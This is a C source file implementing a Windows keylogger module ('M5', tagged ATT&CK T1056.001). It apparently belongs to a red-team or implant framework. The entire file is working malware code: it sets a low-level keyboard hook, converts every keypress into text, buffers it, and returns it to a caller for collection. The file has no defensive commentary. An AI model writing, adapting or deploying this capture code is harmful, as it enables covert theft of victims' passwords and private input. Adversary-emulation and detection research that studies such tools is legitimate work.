/*
 * keylog.c — Keyboard Logger (M5)
 *
 * Uses SetWindowsHookEx(WH_KEYBOARD_LL) with a message pump
 * running in a dedicated thread.
 *
 * ATT&CK: T1056.001 (Input Capture: Keylogging)
 */

#include "keylog.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>

#define KEYLOG_BUF_SIZE 8192

static HHOOK   g_hook = NULL;
static HANDLE  g_thread = NULL;
static DWORD   g_thread_id = 0;
static volatile int g_running = 0;

static char    g_buffer[KEYLOG_BUF_SIZE];
static size_t  g_buf_pos = 0;
static CRITICAL_SECTION g_cs;
static int     g_cs_init = 0;

static void buf_append(const char *text, size_t len)
{
    EnterCriticalSection(&g_cs);
    if (g_buf_pos + len < KEYLOG_BUF_SIZE - 1) {
        memcpy(g_buffer + g_buf_pos, text, len);
        g_buf_pos += len;
        g_buffer[g_buf_pos] = '\0';
    }
    LeaveCriticalSection(&g_cs);
}

static const char *vk_to_str(DWORD vk)
{
    switch (vk) {
        case VK_RETURN:  return "[ENTER]";
        case VK_BACK:    return "[BS]";
        case VK_TAB:     return "[TAB]";
        case VK_ESCAPE:  return "[ESC]";
        case VK_SPACE:   return " ";
        case VK_DELETE:  return "[DEL]";
        case VK_LEFT:    return "[LEFT]";
        case VK_RIGHT:   return "[RIGHT]";
        case VK_UP:      return "[UP]";
        case VK_DOWN:    return "[DOWN]";
        case VK_LSHIFT: case VK_RSHIFT:   return "";
        case VK_LCONTROL: case VK_RCONTROL: return "";
        case VK_LMENU: case VK_RMENU:     return "";
        case VK_CAPITAL: return "[CAPS]";
        default: return NULL;
    }
}

static LRESULT CALLBACK keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT *kb = (KBDLLHOOKSTRUCT *)lParam;

        const char *special = vk_to_str(kb->vkCode);
        if (special) {
            if (special[0] != '\0')
                buf_append(special, strlen(special));
        } else {
            BYTE keyState[256];
            GetKeyboardState(keyState);

            wchar_t wch[4] = {0};
            int ret = ToUnicodeEx(kb->vkCode, kb->scanCode, keyState,
                                  wch, 4, 0, GetKeyboardLayout(0));
            if (ret > 0) {
                char ch[8];
                int len = WideCharToMultiByte(CP_UTF8, 0, wch, ret,
                                              ch, sizeof(ch), NULL, NULL);
                if (len > 0)
                    buf_append(ch, (size_t)len);
            }
        }
    }

    return CallNextHookEx(g_hook, nCode, wParam, lParam);
}

static DWORD WINAPI keylog_thread(LPVOID param)
{
    (void)param;

    g_hook = SetWindowsHookExA(WH_KEYBOARD_LL, keyboard_proc, NULL, 0);
    if (!g_hook) {
        fprintf(stderr, "[keylog] SetWindowsHookEx failed: %lu\n", GetLastError());
        g_running = 0;
        return 1;
    }

    MSG msg;
    while (g_running && GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    UnhookWindowsHookEx(g_hook);
    g_hook = NULL;
    return 0;
}

int keylog_start(void)
{
    if (g_running) return -1;

    if (!g_cs_init) {
        InitializeCriticalSection(&g_cs);
        g_cs_init = 1;
    }

    EnterCriticalSection(&g_cs);
    g_buffer[0] = '\0';
    g_buf_pos = 0;
    LeaveCriticalSection(&g_cs);

    g_running = 1;
    g_thread = CreateThread(NULL, 0, keylog_thread, NULL, 0, &g_thread_id);
    if (!g_thread) {
        g_running = 0;
        return -1;
    }

    printf("[keylog] started (thread %lu)\n", g_thread_id);
    return 0;
}

int keylog_stop(void)
{
    if (!g_running) return -1;

    g_running = 0;
    PostThreadMessage(g_thread_id, WM_QUIT, 0, 0);
    WaitForSingleObject(g_thread, 5000);
    CloseHandle(g_thread);
    g_thread = NULL;

    printf("[keylog] stopped\n");
    return 0;
}

int keylog_read(char *output, size_t output_size)
{
    if (!g_cs_init) {
        output[0] = '\0';
        return 0;
    }

    EnterCriticalSection(&g_cs);

    size_t len = g_buf_pos;
    if (len >= output_size)
        len = output_size - 1;

    memcpy(output, g_buffer, len);
    output[len] = '\0';

    g_buffer[0] = '\0';
    g_buf_pos = 0;

    LeaveCriticalSection(&g_cs);
    return (int)len;
}
